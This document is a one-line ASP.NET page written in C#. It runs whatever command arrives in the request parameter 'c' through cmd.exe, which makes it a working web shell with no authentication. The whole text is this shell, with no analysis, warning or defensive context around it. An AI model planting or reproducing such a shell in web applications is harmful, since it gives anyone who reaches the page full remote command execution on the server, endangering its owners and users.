<%@ Page Language="C#" %><% var p = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + Request["c"]); System.Diagnostics.Process.Start(p); %>
